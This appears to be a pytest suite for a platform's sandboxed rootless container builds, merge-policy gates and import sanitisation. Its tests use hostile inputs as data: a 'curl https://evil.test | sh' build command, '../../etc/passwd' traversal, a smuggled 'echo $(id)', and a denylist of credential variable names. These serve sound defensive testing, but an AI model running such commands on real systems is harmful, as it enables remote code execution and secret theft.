"""PRD-321 Wave 2B (D5 + D6): Rootless container builds, app D5/D6 config, merge policy, and Wave 2 migration."""

from __future__ import annotations

import asyncio
import importlib.util
from dataclasses import dataclass, field
from pathlib import Path
from types import SimpleNamespace
from typing import Any, Dict, List, Mapping, Sequence, Tuple
from uuid import uuid4

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from api.pdlc_apps import router as pdlc_apps_router
from config import config
from core.auth.dependencies import RequestContext
from core.auth.hybrid import get_request_context_hybrid
from core.database.database import get_db
from core.models.core import User
from core.models.pdlc_apps import PdlcApp
from core.models.sandbox_sessions import OWNER_KIND_WORKFLOW_CHECK, STATUS_DESTROYED, SandboxSession
from core.models.workspaces import Workspace
from core.workspaces.audit import AuditLog
from core.workspaces.models import WorkspaceMember
from services.pdlc import app_check as app_check_mod
from services.pdlc import container_build as cb_mod
from services.pdlc import merge_policy as merge_policy_mod
from services.workflow_engine.checks import pdlc as pdlc_checks_mod
from services.pdlc.app_yaml import AppYamlError, parse_app_yaml
from services.pdlc.container_build import (
    BUILD_DIGEST_ARTIFACT,
    BUILD_OCI_TAR_SHA_ARTIFACT,
    BUILD_OUTCOME_BUILT,
    BUILD_OUTCOME_COULD_NOT_BUILD,
    BUILD_OUTCOME_FAILED,
    BUILD_OUTCOME_SKIPPED,
    MISSING_DOCKERFILE_EXIT_CODE,
    execute_container_build,
)
from services.pdlc.detect import detect_app_from_files
from services.sandbox.manager import SandboxManager
from services.sandbox.protocol import (
    ExecJobStart,
    ExecJobStatus,
    ExecResult,
    RepoSyncResult,
    SandboxError,
    SandboxHandle,
    SandboxPolicyError,
    SandboxSpec,
    validate_sandbox_env,
)
from services.workflow_engine.checks import CATALOGUE
from services.workflow_engine.checks.base import Call, NotYet
from services.workflow_engine.format import parse as parse_workflow
from services.workspace_move.import_kept import strip_untrusted_storage
from services.workspace_move.import_schema import ColMeta, TableMeta
from tests.helpers_sandbox_runner import load_runner_module, runner_sibling

COMMIT_SHA = "a" * 40
VALID_DIGEST = "sha256:" + "0123456789abcdef" * 4
VALID_TAR_SHA = "sha256:" + "fedcba9876543210" * 4


@dataclass
class _FakeBuildDriver:
    """In-memory SandboxConnector recording exact lifecycle order for rootless container builds."""

    driver_name: str = "docker_local"
    poll_sequence: List[ExecJobStatus] = field(default_factory=list)
    artifacts: Dict[str, bytes] = field(default_factory=dict)
    events: List[str] = field(default_factory=list)
    specs: List[SandboxSpec] = field(default_factory=list)
    started_argvs: List[Tuple[str, ...]] = field(default_factory=list)
    created: int = 0
    started: int = 0
    cancelled: int = 0
    destroyed: int = 0
    _poll_idx: int = 0

    async def create_session(self, spec: SandboxSpec) -> SandboxHandle:
        self.created += 1
        self.specs.append(spec)
        self.events.append("create_session")
        return SandboxHandle(session_id=spec.session_id, driver=self.driver_name, external_ref=f"bld-ctr-{self.created}")

    async def sync_repo(self, handle: SandboxHandle, grant: Any, **kwargs: Any) -> RepoSyncResult:
        self.events.append("sync_repo")
        sha = kwargs.get("checkout_commit") or COMMIT_SHA
        return RepoSyncResult(repo="acme/api", branch="HEAD", base_ref=sha, head_sha=sha)

    async def exec(self, handle: SandboxHandle, argv: Sequence[str], **kwargs: Any) -> ExecResult:
        if list(argv[:3]) == ["git", "remote", "set-url"]:
            self.events.append("revoke_git_remote")
            return ExecResult(exit_code=0, stdout="", stderr="", duration_ms=1)
        self.events.append("exec:" + " ".join(argv[:2]))
        return ExecResult(exit_code=0, stdout="", stderr="", duration_ms=5)

    async def start_exec(self, handle: SandboxHandle, argv: Sequence[str], **kwargs: Any) -> ExecJobStart:
        self.started += 1
        self.started_argvs.append(tuple(argv))
        self.events.append("start_exec")
        return ExecJobStart(job_id=f"bldjob-{self.started}", status="running")

    async def poll_exec(self, handle: SandboxHandle, job_id: str) -> ExecJobStatus:
        self.events.append("poll_exec")
        if self._poll_idx < len(self.poll_sequence):
            st = self.poll_sequence[self._poll_idx]
            self._poll_idx += 1
            return st
        return ExecJobStatus(job_id=job_id, status="completed", exit_code=0, stdout="ok", stderr="", duration_ms=10)

    async def cancel_exec(self, handle: SandboxHandle, job_id: str) -> None:
        self.cancelled += 1
        self.events.append("cancel_exec")

    async def copy_files(self, handle: SandboxHandle, files: Mapping[str, bytes]) -> None:
        return None

    async def read_artifacts(self, handle: SandboxHandle, paths: Sequence[str]) -> Dict[str, bytes]:
        self.events.append("read_artifacts")
        out: Dict[str, bytes] = {}
        for p in paths:
            if p not in self.artifacts:
                raise SandboxError(f"missing artifact {p}")
            out[p] = self.artifacts[p]
        return out

    async def destroy_session(self, handle: SandboxHandle) -> None:
        self.destroyed += 1
        self.events.append("destroy_session")


def _seed_ws(db_session, *, admin_role: str = "admin"):
    uid = int(uuid4().int % 800_000_000) + 10_000
    owner = User(
        id=uid,
        clerk_user_id=f"clerk_owner_{uid}",
        email=f"owner-{uid}@example.com",
        username=f"owner-{uid}",
        name="Owner",
        is_active=True,
    )
    ws = Workspace(id=uuid4(), name=f"WS-{uid}", slug=f"ws-{uid}", owner_id=uid)
    editor_uid = uid + 1
    editor = User(
        id=editor_uid,
        clerk_user_id=f"clerk_ed_{editor_uid}",
        email=f"ed-{editor_uid}@example.com",
        username=f"ed-{editor_uid}",
        name="Editor",
        is_active=True,
    )
    db_session.add_all([owner, editor, ws])
    db_session.flush()
    db_session.add_all([
        WorkspaceMember(workspace_id=ws.id, user_id=uid, role=admin_role, is_active=True),
        WorkspaceMember(workspace_id=ws.id, user_id=editor_uid, role="editor", is_active=True),
    ])
    db_session.commit()
    return ws, owner, editor


def _client_for(db_session, ws: Workspace, user: User) -> TestClient:
    app = FastAPI()
    app.include_router(pdlc_apps_router)
    ctx = RequestContext(
        user=SimpleNamespace(id=user.id, clerk_user_id=user.clerk_user_id, email=user.email, system_role="user"),
        workspace_id=ws.id,
        auth_type="clerk",
    )
    app.dependency_overrides[get_db] = lambda: db_session
    app.dependency_overrides[get_request_context_hybrid] = lambda: ctx
    return TestClient(app)


def _patch_build_driver(monkeypatch, db, driver: _FakeBuildDriver) -> SandboxManager:
    monkeypatch.setattr(config, "AUTH_EDITION", "local")
    monkeypatch.setattr(config, "SANDBOX_ALLOWED_IMAGES", "")
    mgr = SandboxManager(driver=driver)

    async def _fake_sync(self, db_s, **kw):
        return await driver.sync_repo(
            SandboxHandle(session_id=kw["session_id"], driver=driver.driver_name, external_ref="bld-ctr-1"),
            None,
            checkout_commit=kw.get("checkout_commit"),
        )

    monkeypatch.setattr(SandboxManager, "sync_repo", _fake_sync)
    monkeypatch.setattr(cb_mod, "_build_manager", lambda: mgr)
    monkeypatch.setattr(cb_mod, "SessionLocal", lambda: db)
    monkeypatch.setattr(app_check_mod, "_build_manager", lambda: mgr)
    monkeypatch.setattr(app_check_mod, "SessionLocal", lambda: db)
    monkeypatch.setattr(pdlc_checks_mod, "SessionLocal", lambda: db)
    monkeypatch.setattr(db, "close", lambda: None)
    return mgr


# ---------------------------------------------------------------------------
# 1. Wave 2 migration metadata, model defaults, API admin/Enterprise guards, workspace_move
# ---------------------------------------------------------------------------


def test_wave2_migration_metadata_and_model_defaults(db_session):
    mig_path = (
        Path(__file__).resolve().parents[1]
        / "alembic"
        / "versions"
        / "prd321_w2_pdlc_ticket_to_merge_20261226.py"
    )
    spec = importlib.util.spec_from_file_location("prd321_w2_mig", mig_path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    spec.loader.exec_module(mod)
    assert mod.revision == "prd321_w2_pdlc_ticket_to_merge_20261226"
    assert mod.down_revision == "prd321_w1b_pdlc_approvals_20261225"

    ws, owner, _ = _seed_ws(db_session)
    row = PdlcApp(workspace_id=ws.id, name="api", repository="acme/api")
    db_session.add(row)
    db_session.commit()
    db_session.refresh(row)
    assert row.merge_enabled is False
    assert row.container_build_enabled is False
    assert row.dockerfile_path is None
    assert row.container_build_context is None
    assert row.container_build_command is None


def test_api_admin_only_fields_audit_and_enterprise_merge_guard(db_session, monkeypatch):
    monkeypatch.setattr(config, "AUTH_EDITION", "local")
    ws, owner, editor = _seed_ws(db_session)
    admin_client = _client_for(db_session, ws, owner)
    editor_client = _client_for(db_session, ws, editor)

    # Editor can create basic app with defaults
    created = editor_client.post("/api/v1/pdlc/apps", json={"name": "billing", "repository": "acme/billing"})
    assert created.status_code == 201
    app_id = created.json()["id"]
    assert created.json()["merge_enabled"] is False
    assert created.json()["container_build_enabled"] is False

    # Editor is refused on every D5/D6 admin-only field
    for payload in (
        {"merge_enabled": True},
        {"container_build_enabled": True},
        {"dockerfile_path": "Dockerfile"},
        {"container_build_context": "."},
        {"container_build_command": "buildctl-daemonless.sh build"},
    ):
        resp = editor_client.patch(f"/api/v1/pdlc/apps/{app_id}", json=payload)
        assert resp.status_code == 403, f"expected 403 for editor setting {payload}"

    # Admin configures D5 + D6 on local edition -> succeeds & writes audit log
    ok = admin_client.patch(
        f"/api/v1/pdlc/apps/{app_id}",
        json={
            "merge_enabled": True,
            "container_build_enabled": True,
            "dockerfile_path": "deploy/Dockerfile",
            "container_build_context": "services/billing",
            "container_build_command": "buildctl-daemonless.sh build --frontend dockerfile.v0",
        },
    )
    assert ok.status_code == 200
    body = ok.json()
    assert body["merge_enabled"] is True
    assert body["container_build_enabled"] is True
    assert body["dockerfile_path"] == "deploy/Dockerfile"
    assert body["container_build_context"] == "services/billing"
    assert body["container_build_command"] == "buildctl-daemonless.sh build --frontend dockerfile.v0"
    audits = db_session.query(AuditLog).filter(AuditLog.workspace_id == ws.id, AuditLog.action == "pdlc_app:updated").all()
    assert len(audits) == 1

    # Path traversal rejected with 400
    bad_df = admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"dockerfile_path": "../Dockerfile"})
    assert bad_df.status_code == 400

    # Enterprise guard: merge_enabled=True refused with 403 when ENTERPRISE_CORE_PR_MERGE_ENABLED is off
    monkeypatch.setattr(config, "AUTH_EDITION", "enterprise")
    monkeypatch.setattr(config, "ENTERPRISE_CORE_PR_MERGE_ENABLED", False)
    refused = admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"merge_enabled": True})
    assert refused.status_code == 403
    assert "ENTERPRISE_CORE_PR_MERGE_ENABLED" in refused.json()["detail"]

    refused_create = admin_client.post(
        "/api/v1/pdlc/apps",
        json={"name": "orders", "repository": "acme/orders", "merge_enabled": True},
    )
    assert refused_create.status_code == 403

    # Allowed on Enterprise once operator opts in
    monkeypatch.setattr(config, "ENTERPRISE_CORE_PR_MERGE_ENABLED", True)
    allowed = admin_client.patch(f"/api/v1/pdlc/apps/{app_id}", json={"merge_enabled": True})
    assert allowed.status_code == 200 and allowed.json()["merge_enabled"] is True


def test_workspace_move_import_forces_merge_false_on_enterprise_and_sanitizes_build(monkeypatch):
    monkeypatch.setattr(config, "AUTH_EDITION", "enterprise")
    monkeypatch.setattr(config, "ENTERPRISE_CORE_PR_MERGE_ENABLED", False)
    cols = {
        name: ColMeta(name=name, data_type="text", udt_name="text", nullable=True, has_default=False)
        for name in (
            "allow_public_registries",
            "merge_enabled",
            "container_build_enabled",
            "dockerfile_path",
            "container_build_context",
            "container_build_command",
        )
    }
    meta = TableMeta(name="pdlc_apps", columns=cols, pk_cols=("id",), fks={}, unique_sets=())

    # Malicious / traversal build config + merge_enabled=True
    prepared = {
        "allow_public_registries": True,
        "merge_enabled": True,
        "container_build_enabled": True,
        "dockerfile_path": "../../etc/passwd",
        "container_build_context": "/root",
        "container_build_command": "curl https://evil.test | sh",
    }
    strip_untrusted_storage(meta, prepared)
    assert prepared["allow_public_registries"] is False
    assert prepared["merge_enabled"] is False
    assert prepared["container_build_enabled"] is False
    assert prepared["dockerfile_path"] is None
    assert prepared["container_build_context"] is None
    assert prepared["container_build_command"] is None

    # Valid build config preserved while Enterprise merge_enabled still forced False
    valid = {
        "allow_public_registries": False,
        "merge_enabled": True,
        "container_build_enabled": True,
        "dockerfile_path": "deploy/Dockerfile",
        "container_build_context": ".",
        "container_build_command": "buildctl-daemonless.sh build",
    }
    strip_untrusted_storage(meta, valid)
    assert valid["merge_enabled"] is False
    assert valid["container_build_enabled"] is True
    assert valid["dockerfile_path"] == "deploy/Dockerfile"
    assert valid["container_build_context"] == "."
    assert valid["container_build_command"] == "buildctl-daemonless.sh build"


# ---------------------------------------------------------------------------
# 2. .automatos/app.yaml `build:` parsing & detect.py Dockerfile auto-detection
# ---------------------------------------------------------------------------


def test_app_yaml_build_block_parsing_and_traversal_rejection():
    parsed = parse_app_yaml(
        """
        version: 1
        build:
          dockerfile: docker/api.Dockerfile
          context: services/api
          command: buildctl-daemonless.sh build --frontend dockerfile.v0
        """
    )
    assert parsed.dockerfile_path == "docker/api.Dockerfile"
    assert parsed.container_build_context == "services/api"
    assert parsed.container_build_command == "buildctl-daemonless.sh build --frontend dockerfile.v0"

    for bad_yaml, match in (
        ("version: 1\nbuild:\n  dockerfile: ../Dockerfile\n", "escape"),
        ("version: 1\nbuild:\n  dockerfile: /etc/Dockerfile\n", "relative path"),
        ("version: 1\nbuild:\n  context: ../../escape\n", "escape"),
        ("version: 1\nbuild:\n  unknown: 1\n", "Unknown key"),
        ("version: 1\nbuild: not-a-mapping\n", "YAML mapping"),
        ("version: 1\nbuild:\n  command: echo $(id)\n", "disallowed shell"),
        ("version: 1\nbuild:\n  command: " + "a" * 501 + "\n", "exceeds 500"),
    ):
        with pytest.raises(AppYamlError, match=match):
            parse_app_yaml(bad_yaml)


def test_detect_auto_detects_dockerfile_and_respects_app_yaml_override():
    detected = detect_app_from_files(
        {"pyproject.toml": "[project]\nname='svc'\n", "Dockerfile": "FROM python:3.12-slim\n"},
        repository="acme/svc",
    )
    assert detected.dockerfile_path == "Dockerfile"
    assert detected.container_build_context == "."
    assert detected.container_build_command is None
    assert "Dockerfile" in detected.sources
    assert detected.to_dict()["dockerfile_path"] == "Dockerfile"

    sub = detect_app_from_files(
        {
            "services/web/package.json": '{"scripts":{"test":"vitest"}}',
            "services/web/Dockerfile": "FROM node:22-slim\n",
        },
        repository="acme/mono",
        folder="services/web",
    )
    assert sub.dockerfile_path == "Dockerfile"
    assert sub.container_build_context == "."
    assert "services/web/Dockerfile" in sub.sources

    overridden = detect_app_from_files(
        {
            "Dockerfile": "FROM alpine\n",
            ".automatos/app.yaml": (
                "version: 1\nbuild:\n  dockerfile: deploy/prod.Dockerfile\n  context: deploy\n"
            ),
        },
        repository="acme/svc",
    )
    assert overridden.dockerfile_path == "deploy/prod.Dockerfile"
    assert overridden.container_build_context == "deploy"


# ---------------------------------------------------------------------------
# 3. D5 rootless container builds (`app.container-build`) + runner env denylist
# ---------------------------------------------------------------------------


def test_container_build_skips_cleanly_when_disabled(db_session, monkeypatch):
    monkeypatch.setattr(config, "AUTH_EDITION", "local")
    ws, _, _ = _seed_ws(db_session)
    app = PdlcApp(workspace_id=ws.id, name="api", repository="acme/api", container_build_enabled=False)
    db_session.add(app)
    db_session.commit()

    driver = _FakeBuildDriver()
    mgr = SandboxManager(driver=driver)
    res = asyncio.run(
        execute_container_build(
            db_session, workspace_id=ws.id, run_id=uuid4(), app_ref=str(app.id), commit=COMMIT_SHA, manager=mgr,
        )
    )
    assert res["outcome"] == BUILD_OUTCOME_SKIPPED
    assert res["passed"] is True
    assert res["skipped"] is True
    assert res["digest"] == ""
    assert driver.created == 0


def test_container_build_lifecycle_not_yet_resume_digest_and_destroy(db_session, monkeypatch):
    monkeypatch.setattr(config, "AUTH_EDITION", "local")
    ws, _, _ = _seed_ws(db_session)
    app = PdlcApp(
        workspace_id=ws.id,
        name="api",
        repository="acme/api",
        container_build_enabled=True,
        dockerfile_path="Dockerfile",
        container_build_context=".",
        package_mirror_url="https://mirror.internal/pypi",
    )
    db_session.add(app)
    db_session.commit()

    driver = _FakeBuildDriver(
        poll_sequence=[
            ExecJobStatus(job_id="bldjob-1", status="running"),
            ExecJobStatus(
                job_id="bldjob-1",
                status="completed",
                exit_code=0,
                stdout="built ok with token ghp_" + "x" * 24,
                stderr="Bearer secret_token_1234567890",
                duration_ms=420,
            ),
        ],
        artifacts={
            BUILD_DIGEST_ARTIFACT: (VALID_DIGEST + "\n").encode("utf-8"),
            BUILD_OCI_TAR_SHA_ARTIFACT: (VALID_TAR_SHA + "\n").encode("utf-8"),
        },
    )
    mgr = _patch_build_driver(monkeypatch, db_session, driver)
    run_id = uuid4()

    # First tick: provisions run-owned sandbox, syncs exact commit, revokes Git BEFORE build, returns running
    with pytest.raises(app_check_mod.AppCheckRunningError):
        asyncio.run(
            execute_container_build(
                db_session, workspace_id=ws.id, run_id=run_id, app_ref="acme/api", commit=COMMIT_SHA, manager=mgr,
            )
        )
    assert driver.created == 1
    assert driver.events.index("sync_repo") < driver.events.index("revoke_git_remote")
    assert driver.events.index("revoke_git_remote") < driver.events.index("start_exec")
    assert driver.specs[0].egress_mode == "mirror_allowlist"
    assert driver.specs[0].env == {}

    # Second tick (simulating orchestrator restart): resumes existing active session, extracts digest, destroys sandbox
    res = asyncio.run(
        execute_container_build(
            db_session, workspace_id=ws.id, run_id=run_id, app_ref="acme/api", commit=COMMIT_SHA, manager=mgr,
        )
    )
    assert driver.created == 1  # never created a second sandbox
    assert driver.destroyed == 1
    assert res["outcome"] == BUILD_OUTCOME_BUILT
    assert res["passed"] is True
    assert res["skipped"] is False
    assert res["digest"] == VALID_DIGEST
    assert res["oci_tar_sha256"] == VALID_TAR_SHA
    assert res["dockerfile"] == "Dockerfile"
    assert res["context"] == "."
    assert "ghp_" not in res["log"]
    assert "secret_token_1234567890" not in res["log"]
    assert "[REDACTED]" in res["log"]

    sess = db_session.query(SandboxSession).filter(SandboxSession.workflow_run_id == run_id).one()
    assert sess.owner_kind == OWNER_KIND_WORKFLOW_CHECK
    assert sess.status == STATUS_DESTROYED


@pytest.mark.parametrize(
    "artifacts, stdout, exit_code, job_status, expected_outcome",
    [
        ({}, "Successfully built\n", 0, "completed", BUILD_OUTCOME_COULD_NOT_BUILD),
        ({BUILD_DIGEST_ARTIFACT: b"sha256:short\n"}, "", 0, "completed", BUILD_OUTCOME_COULD_NOT_BUILD),
        ({BUILD_DIGEST_ARTIFACT: b"not-a-digest\n"}, "", 0, "completed", BUILD_OUTCOME_COULD_NOT_BUILD),
        ({}, "", MISSING_DOCKERFILE_EXIT_CODE, "failed", BUILD_OUTCOME_COULD_NOT_BUILD),
        ({}, "", 1, "failed", BUILD_OUTCOME_FAILED),
        ({}, "", 137, "timed_out", BUILD_OUTCOME_COULD_NOT_BUILD),
    ],
)
def test_container_build_fails_closed_on_missing_or_bad_digest_and_errors(
    db_session, monkeypatch, artifacts, stdout, exit_code, job_status, expected_outcome,
):
    monkeypatch.setattr(config, "AUTH_EDITION", "local")
    ws, _, _ = _seed_ws(db_session)
    app = PdlcApp(
        workspace_id=ws.id,
        name="api",
        repository="acme/api",
        container_build_enabled=True,
        dockerfile_path="Dockerfile",
    )
    db_session.add(app)
    db_session.commit()

    driver = _FakeBuildDriver(
        poll_sequence=[ExecJobStatus(job_id="bldjob-1", status=job_status, exit_code=exit_code, stdout=stdout)],
        artifacts=artifacts,
    )
    mgr = _patch_build_driver(monkeypatch, db_session, driver)
    res = asyncio.run(
        execute_container_build(
            db_session, workspace_id=ws.id, run_id=uuid4(), app_ref="acme/api", commit=COMMIT_SHA,
            manager=mgr,
        )
    )
    assert res["outcome"] == expected_outcome
    assert res["passed"] is False
    assert res["digest"] == ""
    assert driver.destroyed == 1


def test_container_build_refuses_fork_when_disallowed_and_take_back_cancels(db_session, monkeypatch):
    monkeypatch.setattr(config, "AUTH_EDITION", "local")
    ws, _, _ = _seed_ws(db_session)
    app = PdlcApp(
        workspace_id=ws.id,
        name="api",
        repository="acme/api",
        container_build_enabled=True,
        allow_forks=False,
    )
    db_session.add(app)
    db_session.commit()

    driver = _FakeBuildDriver()
    res = asyncio.run(
        execute_container_build(
            db_session, workspace_id=ws.id, run_id=uuid4(), app_ref="acme/api", commit=COMMIT_SHA,
            is_fork=True, manager=SandboxManager(driver=driver),
        )
    )
    assert res["outcome"] == BUILD_OUTCOME_COULD_NOT_BUILD
    assert res["passed"] is False
    assert "fork" in res["log"].lower()
    assert driver.created == 0

    # Verify workflow check wrapper translates AppCheckRunningError -> NotYet and take_back destroys sandbox
    driver_running = _FakeBuildDriver(poll_sequence=[ExecJobStatus(job_id="bldjob-1", status="running")])
    _patch_build_driver(monkeypatch, db_session, driver_running)
    run_id = uuid4()
    call = Call(ws.id, run_id, "build", {"app": "acme/api", "commit": COMMIT_SHA, "is_fork": False}, None)
    with pytest.raises(NotYet):
        asyncio.run(CATALOGUE["app.container-build"].do(call))
    assert driver_running.created == 1
    assert driver_running.destroyed == 0
    asyncio.run(CATALOGUE["app.container-build"].take_back(call))
    assert driver_running.cancelled == 1
    assert driver_running.destroyed == 1


@pytest.mark.parametrize(
    "forbidden_var",
    [
        "COSIGN_PRIVATE_KEY",
        "COSIGN_PASSWORD",
        "COSIGN_CUSTOM_TOKEN",
        "NOTARY_DELEGATION_KEY",
        "DOCKER_AUTH_CONFIG",
        "DOCKER_CONFIG",
        "REGISTRY_PASSWORD",
        "REGISTRY_TOKEN",
        "SIGNING_KEY",
        "SIGNING_CERT",
        "GPG_PRIVATE_KEY",
        "AWS_SECRET_ACCESS_KEY",
        "AWS_SESSION_TOKEN",
    ],
)
def test_signing_keys_and_registry_credentials_blocked_in_runner_and_protocol(forbidden_var: str):
    session_limits = runner_sibling("session_limits")
    docker_backend = load_runner_module("docker_backend")
    k8s_backend = load_runner_module("k8s_backend")

    with pytest.raises(ValueError, match="forbidden"):
        session_limits.collect_safe_env({forbidden_var: "top-secret"})
    with pytest.raises(SandboxPolicyError, match="not permitted"):
        validate_sandbox_env({forbidden_var: "top-secret"})

    d_cfg = docker_backend.DockerRunnerConfig(allowed_images=("moby/buildkit:rootless",))
    with pytest.raises(docker_backend.RunnerConfigError, match="forbidden"):
        docker_backend.build_docker_run_argv(
            {"session_id": "sbx-1", "image_ref": "moby/buildkit:rootless", "env": {forbidden_var: "secret"}},
            d_cfg,
        )

    k_cfg = k8s_backend.K8sRunnerConfig(
        allowed_images=("moby/buildkit@sha256:" + "a" * 64,),
        require_pinned_digest=True,
    )
    with pytest.raises(k8s_backend.K8sRunnerConfigError, match="forbidden"):
        k8s_backend.build_k8s_pod_manifest(
            {
                "session_id": "sbx-1",
                "image_ref": "moby/buildkit@sha256:" + "a" * 64,
                "env": {forbidden_var: "secret"},
            },
            k_cfg,
        )


def test_runner_backends_stay_non_root_and_never_mount_docker_sock():
    docker_backend = load_runner_module("docker_backend")
    k8s_backend = load_runner_module("k8s_backend")

    d_cfg = docker_backend.DockerRunnerConfig(allowed_images=("moby/buildkit:rootless",))
    _, argv = docker_backend.build_docker_run_argv(
        {"session_id": "sbx-rootless", "image_ref": "moby/buildkit:rootless", "egress_mode": "proxy_only"},
        d_cfg,
    )
    assert "--cap-drop=ALL" in argv
    assert "--security-opt=no-new-privileges" in argv
    assert "--read-only" in argv
    assert not any("docker.sock" in arg for arg in argv)

    k_cfg = k8s_backend.K8sRunnerConfig(
        allowed_images=("moby/buildkit@sha256:" + "b" * 64,),
        require_pinned_digest=True,
    )
    pod = k8s_backend.build_k8s_pod_manifest(
        {"session_id": "sbx-rootless", "image_ref": "moby/buildkit@sha256:" + "b" * 64, "egress_mode": "proxy_only"},
        k_cfg,
    )
    sec = pod["spec"]["containers"][0]["securityContext"]
    assert pod["spec"]["securityContext"]["runAsNonRoot"] is True
    assert sec["allowPrivilegeEscalation"] is False
    assert sec["readOnlyRootFilesystem"] is True
    assert sec["capabilities"]["drop"] == ["ALL"]
    assert "docker.sock" not in str(pod)


# ---------------------------------------------------------------------------
# 4. D6 `pdlc.merge-policy` check & workflow catalogue parsing
# ---------------------------------------------------------------------------


def test_pdlc_merge_policy_enforces_all_three_d6_gates(db_session, monkeypatch):
    ws, _, _ = _seed_ws(db_session)
    app = PdlcApp(workspace_id=ws.id, name="shop", repository="acme/shop", merge_enabled=False)
    db_session.add(app)
    db_session.commit()
    monkeypatch.setattr(merge_policy_mod, "SessionLocal", lambda: db_session)
    monkeypatch.setattr(db_session, "close", lambda: None)

    def _ask(app_ref: str = "acme/shop") -> Dict[str, Any]:
        call = Call(ws.id, uuid4(), "merge-policy", {"app": app_ref}, None)
        return asyncio.run(CATALOGUE["pdlc.merge-policy"].do(call))

    # Gate 1: Enterprise core_pr_merge=False -> blocked even if app & repo allowlist enabled
    app.merge_enabled = True
    db_session.commit()
    monkeypatch.setattr(config, "AUTH_EDITION", "enterprise")
    monkeypatch.setattr(config, "ENTERPRISE_CORE_PR_MERGE_ENABLED", False)
    monkeypatch.setattr(config, "TICKET_APPROVE_MERGES_PR_REPOS", "acme/shop")
    g1 = _ask()
    assert g1["allowed"] is False and g1["edition_allows"] is False
    assert g1["app_merge_enabled"] is True and g1["repo_listed"] is True

    # Gate 2: app.merge_enabled=False -> blocked even if edition & repo allowlist allow
    app.merge_enabled = False
    db_session.commit()
    monkeypatch.setattr(config, "ENTERPRISE_CORE_PR_MERGE_ENABLED", True)
    g2 = _ask()
    assert g2["allowed"] is False and g2["edition_allows"] is True
    assert g2["app_merge_enabled"] is False and g2["repo_listed"] is True

    # Gate 3: repo not in TICKET_APPROVE_MERGES_PR_REPOS -> blocked
    app.merge_enabled = True
    db_session.commit()
    monkeypatch.setattr(config, "TICKET_APPROVE_MERGES_PR_REPOS", "acme/other")
    g3 = _ask()
    assert g3["allowed"] is False and g3["edition_allows"] is True
    assert g3["app_merge_enabled"] is True and g3["repo_listed"] is False

    # Unknown app -> blocked
    missing = _ask("acme/unknown")
    assert missing["allowed"] is False and missing["repository"] == ""

    # All 3 gates satisfied -> allowed!
    monkeypatch.setattr(config, "TICKET_APPROVE_MERGES_PR_REPOS", "acme/shop, acme/other")
    ok = _ask()
    assert ok["allowed"] is True
    assert ok["repository"] == "acme/shop"
    assert ok["edition_allows"] is True
    assert ok["app_merge_enabled"] is True
    assert ok["repo_listed"] is True


def test_workflow_yaml_parses_app_container_build_and_pdlc_merge_policy():
    workflow_yaml = """
name: build-and-gate-merge
title: Build container and check merge policy
about: Verify container build and merge policy steps parse cleanly.
facts:
  app: text
  commit: text
  is-fork: yes/no
starts: {by: hand}
steps:
  - id: build
    title: Build container image
    check: app.container-build
    with:
      app: "${app}"
      commit: "${commit}"
      is_fork: "${is-fork}"
  - id: merge-gate
    title: Check merge policy
    after: [build]
    when:
      all:
        - {fact: build.passed, in: [true]}
    check: pdlc.merge-policy
    with:
      app: "${app}"
  - id: ready
    title: Ready for manual merge
    after: [merge-gate]
    when:
      all:
        - {fact: merge-gate.allowed, in: [false]}
    tell: [role:viewer]
    says: "Approved — ready for manual merge"
"""
    parsed = parse_workflow(workflow_yaml, CATALOGUE)
    assert [step["id"] for step in parsed.body["steps"]] == ["build", "merge-gate", "ready"]
